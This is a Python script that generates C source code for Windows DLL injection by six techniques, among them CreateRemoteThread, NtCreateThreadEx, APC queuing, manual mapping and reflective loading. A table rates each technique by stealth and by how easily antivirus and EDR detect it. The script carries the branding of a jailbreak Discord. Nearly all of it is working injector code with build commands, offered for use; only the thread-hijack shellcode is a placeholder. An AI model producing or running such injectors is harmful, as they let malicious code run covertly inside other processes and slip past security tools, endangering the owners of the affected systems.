#!/usr/bin/env python3
"""
dll_loader.py — DLL injection code generator for supertool.
Built by Olivia — https://discord.gg/ojailbreaks

Generates complete injection source code for multiple techniques:
  - CreateRemoteThread (classic)
  - NtCreateThreadEx (stealthier)
  - APC injection (QueueUserAPC)
  - Thread hijacking (SetThreadContext)
  - Manual mapping (no LoadLibrary)
  - Reflective loading

Usage:
    python dll_loader.py --technique crt --dll payload.dll --output injector.c
    python dll_loader.py --technique manual-map --dll payload.dll --output injector.c
    python dll_loader.py --technique apc --dll payload.dll --output injector.c
    python dll_loader.py --list
"""

import sys, os, json, argparse, textwrap

try:  # keep unicode output alive when stdout is a pipe (cp1252 console)
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass


TECHNIQUES = {
    'crt': {
        'name': 'CreateRemoteThread',
        'stealth': 'low',
        'description': 'Classic injection — OpenProcess + VirtualAllocEx + WriteProcessMemory + CreateRemoteThread calling LoadLibraryA',
        'detection': 'trivial — every AV/EDR hooks CreateRemoteThread',
    },
    'ntcreate': {
        'name': 'NtCreateThreadEx',
        'stealth': 'medium',
        'description': 'Direct syscall thread creation — bypasses usermode CreateRemoteThread hooks',
        'detection': 'moderate — kernel callbacks still fire',
    },
    'apc': {
        'name': 'APC Injection',
        'stealth': 'medium',
        'description': 'QueueUserAPC to alertable thread — no new thread creation',
        'detection': 'moderate — requires alertable thread in target',
    },
    'hijack': {
        'name': 'Thread Hijacking',
        'stealth': 'medium-high',
        'description': 'SuspendThread + SetThreadContext to redirect RIP/EIP to shellcode',
        'detection': 'harder — no new thread, but context modification is suspicious',
    },
    'manual-map': {
        'name': 'Manual Mapping',
        'stealth': 'high',
        'description': 'Full manual PE loader — resolves imports, applies relocations, calls DllMain. No LoadLibrary, no LdrLoadDll, no module in PEB',
        'detection': 'hard — no module list entry, but executable memory region visible',
    },
    'reflective': {
        'name': 'Reflective DLL Injection',
        'stealth': 'high',
        'description': 'DLL loads itself from memory — ReflectiveLoader export. No disk touch, no LoadLibrary',
        'detection': 'hard — similar to manual map but DLL must export ReflectiveLoader',
    },
}


def gen_crt(dll_path, arch):
    return textwrap.dedent(f'''\
    /*
     * CreateRemoteThread DLL Injector
     * Built by Olivia — https://discord.gg/ojailbreaks
     *
     * Build: cl /nologo /W4 injector.c /Fe:injector.exe
     * Usage: injector.exe <PID>
     */
    #include <windows.h>
    #include <stdio.h>
    #include <tlhelp32.h>

    #define DLL_PATH "{dll_path}"

    DWORD FindProcess(const char* name) {{
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap == INVALID_HANDLE_VALUE) return 0;
        PROCESSENTRY32 pe = {{ .dwSize = sizeof(pe) }};
        if (Process32First(snap, &pe)) {{
            do {{
                if (_stricmp(pe.szExeFile, name) == 0) {{
                    CloseHandle(snap);
                    return pe.th32ProcessID;
                }}
            }} while (Process32Next(snap, &pe));
        }}
        CloseHandle(snap);
        return 0;
    }}

    int main(int argc, char* argv[]) {{
        if (argc < 2) {{
            printf("usage: %s <PID | process_name>\\n", argv[0]);
            return 1;
        }}

        DWORD pid = atoi(argv[1]);
        if (pid == 0) pid = FindProcess(argv[1]);
        if (pid == 0) {{
            printf("[!] process not found: %s\\n", argv[1]);
            return 1;
        }}

        printf("[*] target PID: %lu\\n", pid);

        HANDLE hProc = OpenProcess(
            PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
            PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION,
            FALSE, pid);
        if (!hProc) {{
            printf("[!] OpenProcess failed: %lu\\n", GetLastError());
            return 1;
        }}

        size_t pathLen = strlen(DLL_PATH) + 1;
        LPVOID remoteBuf = VirtualAllocEx(hProc, NULL, pathLen,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remoteBuf) {{
            printf("[!] VirtualAllocEx failed: %lu\\n", GetLastError());
            CloseHandle(hProc);
            return 1;
        }}

        if (!WriteProcessMemory(hProc, remoteBuf, DLL_PATH, pathLen, NULL)) {{
            printf("[!] WriteProcessMemory failed: %lu\\n", GetLastError());
            VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE);
            CloseHandle(hProc);
            return 1;
        }}

        HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
        FARPROC pLoadLib = GetProcAddress(hKernel32, "LoadLibraryA");

        HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
            (LPTHREAD_START_ROUTINE)pLoadLib, remoteBuf, 0, NULL);
        if (!hThread) {{
            printf("[!] CreateRemoteThread failed: %lu\\n", GetLastError());
            VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE);
            CloseHandle(hProc);
            return 1;
        }}

        printf("[+] thread created, waiting for DLL load...\\n");
        WaitForSingleObject(hThread, 5000);

        DWORD exitCode = 0;
        GetExitCodeThread(hThread, &exitCode);
        printf("[+] DLL base: 0x%lX\\n", exitCode);

        CloseHandle(hThread);
        VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }}
    ''')


def gen_ntcreate(dll_path, arch):
    return textwrap.dedent(f'''\
    /*
     * NtCreateThreadEx DLL Injector
     * Built by Olivia — https://discord.gg/ojailbreaks
     *
     * Build: cl /nologo /W4 injector.c /Fe:injector.exe
     * Usage: injector.exe <PID>
     */
    #include <windows.h>
    #include <stdio.h>

    #define DLL_PATH "{dll_path}"

    typedef NTSTATUS(NTAPI* pNtCreateThreadEx)(
        PHANDLE ThreadHandle,
        ACCESS_MASK DesiredAccess,
        PVOID ObjectAttributes,
        HANDLE ProcessHandle,
        PVOID StartRoutine,
        PVOID Argument,
        ULONG CreateFlags,
        SIZE_T ZeroBits,
        SIZE_T StackSize,
        SIZE_T MaximumStackSize,
        PVOID AttributeList);

    int main(int argc, char* argv[]) {{
        if (argc < 2) {{
            printf("usage: %s <PID>\\n", argv[0]);
            return 1;
        }}

        DWORD pid = atoi(argv[1]);
        printf("[*] target PID: %lu\\n", pid);

        HANDLE hProc = OpenProcess(
            PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProc) {{
            printf("[!] OpenProcess failed: %lu\\n", GetLastError());
            return 1;
        }}

        size_t pathLen = strlen(DLL_PATH) + 1;
        LPVOID remoteBuf = VirtualAllocEx(hProc, NULL, pathLen,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        WriteProcessMemory(hProc, remoteBuf, DLL_PATH, pathLen, NULL);

        HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
        pNtCreateThreadEx NtCreateThreadEx =
            (pNtCreateThreadEx)GetProcAddress(hNtdll, "NtCreateThreadEx");

        if (!NtCreateThreadEx) {{
            printf("[!] NtCreateThreadEx not found\\n");
            CloseHandle(hProc);
            return 1;
        }}

        FARPROC pLoadLib = GetProcAddress(
            GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

        HANDLE hThread = NULL;
        NTSTATUS status = NtCreateThreadEx(
            &hThread,
            THREAD_ALL_ACCESS,
            NULL,
            hProc,
            (PVOID)pLoadLib,
            remoteBuf,
            0,       /* CreateFlags — 0 = run immediately */
            0, 0, 0, /* ZeroBits, StackSize, MaxStackSize */
            NULL);    /* AttributeList */

        if (status != 0) {{
            printf("[!] NtCreateThreadEx failed: 0x%lX\\n", status);
            CloseHandle(hProc);
            return 1;
        }}

        printf("[+] thread created via NtCreateThreadEx\\n");
        WaitForSingleObject(hThread, 5000);

        CloseHandle(hThread);
        VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }}
    ''')


def gen_apc(dll_path, arch):
    return textwrap.dedent(f'''\
    /*
     * APC Injection — QueueUserAPC
     * Built by Olivia — https://discord.gg/ojailbreaks
     *
     * Build: cl /nologo /W4 injector.c /Fe:injector.exe
     * Usage: injector.exe <PID>
     *
     * Queues LoadLibraryA APC to every thread in target process.
     * Fires when any thread enters alertable wait.
     */
    #include <windows.h>
    #include <stdio.h>
    #include <tlhelp32.h>

    #define DLL_PATH "{dll_path}"

    int main(int argc, char* argv[]) {{
        if (argc < 2) {{
            printf("usage: %s <PID>\\n", argv[0]);
            return 1;
        }}

        DWORD pid = atoi(argv[1]);
        printf("[*] target PID: %lu\\n", pid);

        HANDLE hProc = OpenProcess(
            PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid);
        if (!hProc) {{
            printf("[!] OpenProcess failed: %lu\\n", GetLastError());
            return 1;
        }}

        size_t pathLen = strlen(DLL_PATH) + 1;
        LPVOID remoteBuf = VirtualAllocEx(hProc, NULL, pathLen,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        WriteProcessMemory(hProc, remoteBuf, DLL_PATH, pathLen, NULL);

        FARPROC pLoadLib = GetProcAddress(
            GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
        THREADENTRY32 te = {{ .dwSize = sizeof(te) }};
        int queued = 0;

        if (Thread32First(snap, &te)) {{
            do {{
                if (te.th32OwnerProcessID != pid) continue;

                HANDLE hThread = OpenThread(
                    THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                    FALSE, te.th32ThreadID);
                if (!hThread) continue;

                if (QueueUserAPC((PAPCFUNC)pLoadLib, hThread,
                    (ULONG_PTR)remoteBuf)) {{
                    printf("[+] APC queued to TID %lu\\n", te.th32ThreadID);
                    queued++;
                }}

                CloseHandle(hThread);
            }} while (Thread32Next(snap, &te));
        }}
        CloseHandle(snap);

        printf("[*] queued %d APCs — DLL loads when thread enters alertable wait\\n", queued);
        CloseHandle(hProc);
        return 0;
    }}
    ''')


def gen_hijack(dll_path, arch):
    is64 = arch == 'x64'
    rip_reg = 'Rip' if is64 else 'Eip'
    ctx_flag = 'CONTEXT_FULL' if is64 else 'CONTEXT_FULL'
    return textwrap.dedent(f'''\
    /*
     * Thread Hijacking Injector
     * Built by Olivia — https://discord.gg/ojailbreaks
     *
     * Build: cl /nologo /W4 injector.c /Fe:injector.exe
     * Usage: injector.exe <PID> <TID>
     *
     * Suspends thread, rewrites {rip_reg} to shellcode that calls
     * LoadLibraryA, then resumes original execution.
     */
    #include <windows.h>
    #include <stdio.h>

    #define DLL_PATH "{dll_path}"

    /*
     * Shellcode layout ({"x64" if is64 else "x86"}):
     *   - save registers
     *   - call LoadLibraryA(DLL_PATH)
     *   - restore registers
     *   - jmp back to original {rip_reg}
     */
    int main(int argc, char* argv[]) {{
        if (argc < 3) {{
            printf("usage: %s <PID> <TID>\\n", argv[0]);
            return 1;
        }}

        DWORD pid = atoi(argv[1]);
        DWORD tid = atoi(argv[2]);

        HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProc) {{
            printf("[!] OpenProcess failed: %lu\\n", GetLastError());
            return 1;
        }}

        HANDLE hThread = OpenThread(
            THREAD_ALL_ACCESS, FALSE, tid);
        if (!hThread) {{
            printf("[!] OpenThread failed: %lu\\n", GetLastError());
            CloseHandle(hProc);
            return 1;
        }}

        SuspendThread(hThread);

        CONTEXT ctx = {{ .ContextFlags = {ctx_flag} }};
        GetThreadContext(hThread, &ctx);
        printf("[*] original {rip_reg}: 0x%llX\\n",
            (unsigned long long)ctx.{rip_reg});

        /* write DLL path */
        size_t pathLen = strlen(DLL_PATH) + 1;
        LPVOID remotePath = VirtualAllocEx(hProc, NULL, pathLen,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        WriteProcessMemory(hProc, remotePath, DLL_PATH, pathLen, NULL);

        /* build shellcode */
        FARPROC pLoadLib = GetProcAddress(
            GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

        {"" if is64 else "/* x86 shellcode */"}
        unsigned char shellcode[] = {{
    {"    /* x64: sub rsp,0x28; mov rcx,<path>; mov rax,<LoadLib>; call rax; add rsp,0x28; mov rax,<orig_rip>; jmp rax */" if is64 else "    /* x86: push <path>; call <LoadLib>; push <orig_eip>; ret */"}
            0x90, 0x90, 0x90, 0x90, /* NOP sled — placeholder */
            0xCC  /* INT3 breakpoint — replace with actual shellcode */
        }};

        /*
         * NOTE: complete shellcode generation depends on target arch.
         * This template shows the structure — fill shellcode bytes
         * for your target or use shellcode_lab to generate them.
         *
         * Key addresses to patch into shellcode:
         *   LoadLibraryA: 0x%p
         *   DLL path:     0x%p
         *   Return addr:  0x%llX
         */
        printf("[*] LoadLibraryA @ %p\\n", (void*)pLoadLib);
        printf("[*] remote path  @ %p\\n", remotePath);
        printf("[*] return addr  @ 0x%llX\\n",
            (unsigned long long)ctx.{rip_reg});

        printf("[!] shellcode template — patch bytes for your target\\n");
        printf("[*] use shellcode_lab.py to generate arch-specific stub\\n");

        /* when shellcode is ready:
        LPVOID remoteCode = VirtualAllocEx(hProc, NULL, sizeof(shellcode),
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        WriteProcessMemory(hProc, remoteCode, shellcode, sizeof(shellcode), NULL);
        ctx.{rip_reg} = (DWORD{"64" if is64 else ""})remoteCode;
        SetThreadContext(hThread, &ctx);
        */

        ResumeThread(hThread);
        CloseHandle(hThread);
        CloseHandle(hProc);
        return 0;
    }}
    ''')


def gen_manual_map(dll_path, arch):
    is64 = arch == 'x64'
    return textwrap.dedent(f'''\
    /*
     * Manual Map DLL Injector
     * Built by Olivia — https://discord.gg/ojailbreaks
     *
     * Build: cl /nologo /W4 injector.c /Fe:injector.exe
     * Usage: injector.exe <PID>
     *
     * Reads DLL from disk, maps sections into target, resolves imports,
     * applies relocations, calls DllMain — all without LoadLibrary.
     * DLL won't appear in module list (PEB.Ldr).
     */
    #include <windows.h>
    #include <stdio.h>

    #define DLL_PATH "{dll_path}"

    typedef BOOL(WINAPI* pDllMain)(HINSTANCE, DWORD, LPVOID);

    typedef struct {{
        PVOID ImageBase;
        PVOID NtHeaders;
        PVOID LoadLibraryA;
        PVOID GetProcAddress;
    }} MANUAL_MAP_DATA;

    /*
     * Loader stub — runs inside target process.
     * Resolves imports, applies relocations, calls DllMain.
     */
    DWORD WINAPI LoaderStub(MANUAL_MAP_DATA* pData) {{
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)pData->ImageBase;
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)
            ((BYTE*)pData->ImageBase + dos->e_lfanew);

        typedef HMODULE(WINAPI* fnLoadLibraryA)(LPCSTR);
        typedef FARPROC(WINAPI* fnGetProcAddress)(HMODULE, LPCSTR);
        fnLoadLibraryA _LoadLibraryA = (fnLoadLibraryA)pData->LoadLibraryA;
        fnGetProcAddress _GetProcAddress = (fnGetProcAddress)pData->GetProcAddress;

        BYTE* base = (BYTE*)pData->ImageBase;

        /* relocations */
        PIMAGE_DATA_DIRECTORY relocDir = &nt->OptionalHeader.DataDirectory[
            IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (relocDir->Size) {{
            DWORD_PTR delta = (DWORD_PTR)base - nt->OptionalHeader.ImageBase;
            PIMAGE_BASE_RELOCATION reloc = (PIMAGE_BASE_RELOCATION)
                (base + relocDir->VirtualAddress);
            while (reloc->VirtualAddress) {{
                DWORD count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
                WORD* entries = (WORD*)(reloc + 1);
                for (DWORD i = 0; i < count; i++) {{
                    if ((entries[i] >> 12) == IMAGE_REL_BASED_HIGHLOW) {{
                        DWORD* patch = (DWORD*)(base + reloc->VirtualAddress +
                            (entries[i] & 0xFFF));
                        *patch += (DWORD)delta;
                    }}
    {"            else if ((entries[i] >> 12) == IMAGE_REL_BASED_DIR64) {" if is64 else ""}
    {"                ULONGLONG* patch = (ULONGLONG*)(base + reloc->VirtualAddress +" if is64 else ""}
    {"                    (entries[i] & 0xFFF));" if is64 else ""}
    {"                *patch += delta;" if is64 else ""}
    {"            }" if is64 else ""}
                }}
                reloc = (PIMAGE_BASE_RELOCATION)
                    ((BYTE*)reloc + reloc->SizeOfBlock);
            }}
        }}

        /* imports */
        PIMAGE_DATA_DIRECTORY importDir = &nt->OptionalHeader.DataDirectory[
            IMAGE_DIRECTORY_ENTRY_IMPORT];
        if (importDir->Size) {{
            PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)
                (base + importDir->VirtualAddress);
            while (imp->Name) {{
                HMODULE hMod = _LoadLibraryA((char*)(base + imp->Name));
                PIMAGE_THUNK_DATA thunk = (PIMAGE_THUNK_DATA)
                    (base + imp->FirstThunk);
                PIMAGE_THUNK_DATA origThunk = imp->OriginalFirstThunk ?
                    (PIMAGE_THUNK_DATA)(base + imp->OriginalFirstThunk) :
                    thunk;
                while (origThunk->u1.AddressOfData) {{
                    if (IMAGE_SNAP_BY_ORDINAL(origThunk->u1.Ordinal)) {{
                        thunk->u1.Function = (ULONG_PTR)_GetProcAddress(
                            hMod, (LPCSTR)IMAGE_ORDINAL(origThunk->u1.Ordinal));
                    }} else {{
                        PIMAGE_IMPORT_BY_NAME ibn = (PIMAGE_IMPORT_BY_NAME)
                            (base + origThunk->u1.AddressOfData);
                        thunk->u1.Function = (ULONG_PTR)_GetProcAddress(
                            hMod, ibn->Name);
                    }}
                    thunk++;
                    origThunk++;
                }}
                imp++;
            }}
        }}

        /* TLS callbacks */
        PIMAGE_DATA_DIRECTORY tlsDir = &nt->OptionalHeader.DataDirectory[
            IMAGE_DIRECTORY_ENTRY_TLS];
        if (tlsDir->Size) {{
            PIMAGE_TLS_DIRECTORY tls = (PIMAGE_TLS_DIRECTORY)
                (base + tlsDir->VirtualAddress);
            PIMAGE_TLS_CALLBACK* callbacks = (PIMAGE_TLS_CALLBACK*)
                tls->AddressOfCallBacks;
            if (callbacks) {{
                while (*callbacks) {{
                    (*callbacks)((PVOID)base, DLL_PROCESS_ATTACH, NULL);
                    callbacks++;
                }}
            }}
        }}

        /* DllMain */
        pDllMain entry = (pDllMain)(base + nt->OptionalHeader.AddressOfEntryPoint);
        entry((HINSTANCE)base, DLL_PROCESS_ATTACH, NULL);

        return 0;
    }}

    /* marker for stub size calculation */
    void LoaderStubEnd(void) {{}}

    int main(int argc, char* argv[]) {{
        if (argc < 2) {{
            printf("usage: %s <PID>\\n", argv[0]);
            return 1;
        }}

        DWORD pid = atoi(argv[1]);
        printf("[*] target PID: %lu\\n", pid);

        /* read DLL */
        HANDLE hFile = CreateFileA(DLL_PATH, GENERIC_READ, FILE_SHARE_READ,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {{
            printf("[!] cannot open DLL: %s\\n", DLL_PATH);
            return 1;
        }}

        DWORD fileSize = GetFileSize(hFile, NULL);
        BYTE* rawDll = (BYTE*)VirtualAlloc(NULL, fileSize,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        ReadFile(hFile, rawDll, fileSize, NULL, NULL);
        CloseHandle(hFile);

        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)rawDll;
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(rawDll + dos->e_lfanew);

        printf("[*] DLL image size: 0x%lX\\n",
            nt->OptionalHeader.SizeOfImage);

        HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProc) {{
            printf("[!] OpenProcess failed: %lu\\n", GetLastError());
            return 1;
        }}

        /* alloc image in target */
        LPVOID remoteBase = VirtualAllocEx(hProc, NULL,
            nt->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!remoteBase) {{
            printf("[!] VirtualAllocEx failed: %lu\\n", GetLastError());
            CloseHandle(hProc);
            return 1;
        }}

        printf("[+] remote base: %p\\n", remoteBase);

        /* write headers */
        WriteProcessMemory(hProc, remoteBase, rawDll,
            nt->OptionalHeader.SizeOfHeaders, NULL);

        /* write sections */
        PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
        for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {{
            if (sec[i].SizeOfRawData) {{
                WriteProcessMemory(hProc,
                    (BYTE*)remoteBase + sec[i].VirtualAddress,
                    rawDll + sec[i].PointerToRawData,
                    sec[i].SizeOfRawData, NULL);
            }}
        }}

        /* write loader data */
        MANUAL_MAP_DATA mapData = {{
            .ImageBase = remoteBase,
            .NtHeaders = (BYTE*)remoteBase + dos->e_lfanew,
            .LoadLibraryA = (PVOID)GetProcAddress(
                GetModuleHandleA("kernel32.dll"), "LoadLibraryA"),
            .GetProcAddress = (PVOID)GetProcAddress(
                GetModuleHandleA("kernel32.dll"), "GetProcAddress"),
        }};

        LPVOID remoteData = VirtualAllocEx(hProc, NULL,
            sizeof(MANUAL_MAP_DATA),
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        WriteProcessMemory(hProc, remoteData, &mapData,
            sizeof(MANUAL_MAP_DATA), NULL);

        /* write loader stub */
        SIZE_T stubSize = (SIZE_T)LoaderStubEnd - (SIZE_T)LoaderStub;
        LPVOID remoteStub = VirtualAllocEx(hProc, NULL, stubSize,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        WriteProcessMemory(hProc, remoteStub, LoaderStub, stubSize, NULL);

        printf("[+] stub @ %p, data @ %p\\n", remoteStub, remoteData);

        HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
            (LPTHREAD_START_ROUTINE)remoteStub, remoteData, 0, NULL);

        WaitForSingleObject(hThread, 10000);
        printf("[+] manual map complete\\n");

        CloseHandle(hThread);
        VirtualFreeEx(hProc, remoteData, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, remoteStub, 0, MEM_RELEASE);
        /* NOTE: don't free remoteBase — the DLL lives there now */
        VirtualFree(rawDll, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }}
    ''')


def gen_reflective(dll_path, arch):
    return textwrap.dedent(f'''\
    /*
     * Reflective DLL Injection Loader
     * Built by Olivia — https://discord.gg/ojailbreaks
     *
     * Build: cl /nologo /W4 injector.c /Fe:injector.exe
     * Usage: injector.exe <PID>
     *
     * DLL must export: DWORD ReflectiveLoader(VOID)
     * The export performs its own PE loading from memory.
     */
    #include <windows.h>
    #include <stdio.h>

    #define DLL_PATH "{dll_path}"

    DWORD FindReflectiveLoaderOffset(BYTE* rawDll) {{
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)rawDll;
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(rawDll + dos->e_lfanew);

        PIMAGE_DATA_DIRECTORY exportDir = &nt->OptionalHeader.DataDirectory[
            IMAGE_DIRECTORY_ENTRY_EXPORT];
        if (!exportDir->Size) return 0;

        PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)
            (rawDll + exportDir->VirtualAddress);
        DWORD* names = (DWORD*)(rawDll + exports->AddressOfNames);
        WORD* ordinals = (WORD*)(rawDll + exports->AddressOfNameOrdinals);
        DWORD* funcs = (DWORD*)(rawDll + exports->AddressOfFunctions);

        for (DWORD i = 0; i < exports->NumberOfNames; i++) {{
            char* name = (char*)(rawDll + names[i]);
            if (strcmp(name, "ReflectiveLoader") == 0) {{
                return funcs[ordinals[i]];
            }}
        }}
        return 0;
    }}

    int main(int argc, char* argv[]) {{
        if (argc < 2) {{
            printf("usage: %s <PID>\\n", argv[0]);
            return 1;
        }}

        DWORD pid = atoi(argv[1]);
        printf("[*] target PID: %lu\\n", pid);

        /* read DLL */
        HANDLE hFile = CreateFileA(DLL_PATH, GENERIC_READ, FILE_SHARE_READ,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {{
            printf("[!] cannot open: %s\\n", DLL_PATH);
            return 1;
        }}

        DWORD fileSize = GetFileSize(hFile, NULL);
        BYTE* rawDll = (BYTE*)malloc(fileSize);
        ReadFile(hFile, rawDll, fileSize, NULL, NULL);
        CloseHandle(hFile);

        DWORD loaderRVA = FindReflectiveLoaderOffset(rawDll);
        if (!loaderRVA) {{
            printf("[!] ReflectiveLoader export not found\\n");
            printf("[!] DLL must export: DWORD ReflectiveLoader(VOID)\\n");
            free(rawDll);
            return 1;
        }}
        printf("[+] ReflectiveLoader RVA: 0x%lX\\n", loaderRVA);

        HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProc) {{
            printf("[!] OpenProcess failed: %lu\\n", GetLastError());
            free(rawDll);
            return 1;
        }}

        /* write raw DLL to target */
        LPVOID remoteDll = VirtualAllocEx(hProc, NULL, fileSize,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        WriteProcessMemory(hProc, remoteDll, rawDll, fileSize, NULL);

        /* execute ReflectiveLoader in target */
        LPVOID remoteLoader = (BYTE*)remoteDll + loaderRVA;
        printf("[+] remote loader: %p\\n", remoteLoader);

        HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
            (LPTHREAD_START_ROUTINE)remoteLoader, remoteDll, 0, NULL);

        WaitForSingleObject(hThread, 10000);
        printf("[+] reflective load complete\\n");

        CloseHandle(hThread);
        free(rawDll);
        CloseHandle(hProc);
        return 0;
    }}
    ''')


GENERATORS = {
    'crt': gen_crt,
    'ntcreate': gen_ntcreate,
    'apc': gen_apc,
    'hijack': gen_hijack,
    'manual-map': gen_manual_map,
    'reflective': gen_reflective,
}


def main():
    ap = argparse.ArgumentParser(description='dll_loader — injection code generator. Built by Olivia.')
    ap.add_argument('--technique', '-t', choices=list(TECHNIQUES.keys()),
                    help='injection technique')
    ap.add_argument('--dll', '-d', default='payload.dll', help='DLL path to inject')
    ap.add_argument('--arch', '-a', choices=['x86', 'x64'], default='x64',
                    help='target architecture (default: x64)')
    ap.add_argument('--output', '-o', help='output .c file')
    ap.add_argument('--list', '-l', action='store_true', help='list techniques')
    ap.add_argument('--json', action='store_true')
    args = ap.parse_args()

    if args.list:
        if args.json:
            print(json.dumps(TECHNIQUES, indent=2))
        else:
            print(f"\n  {'='*60}")
            print(f"  DLL INJECTION TECHNIQUES")
            print(f"  {'='*60}\n")
            for key, info in TECHNIQUES.items():
                print(f"  [{key}] {info['name']}")
                print(f"    stealth:   {info['stealth']}")
                print(f"    detection: {info['detection']}")
                print(f"    {info['description']}")
                print()
        return

    if not args.technique:
        print("[!] specify --technique or --list")
        sys.exit(1)

    # normalize DLL path (backslash escape for C string)
    dll_path = os.path.abspath(args.dll).replace('\\', '\\\\')

    gen = GENERATORS[args.technique]
    code = gen(dll_path, args.arch)

    if args.output:
        with open(args.output, 'w') as f:
            f.write(code)
        print(f"[+] generated: {args.output} ({TECHNIQUES[args.technique]['name']})")
        print(f"[*] build: cl /nologo /W4 {args.output} /Fe:injector.exe")
    else:
        print(code)


if __name__ == '__main__':
    main()
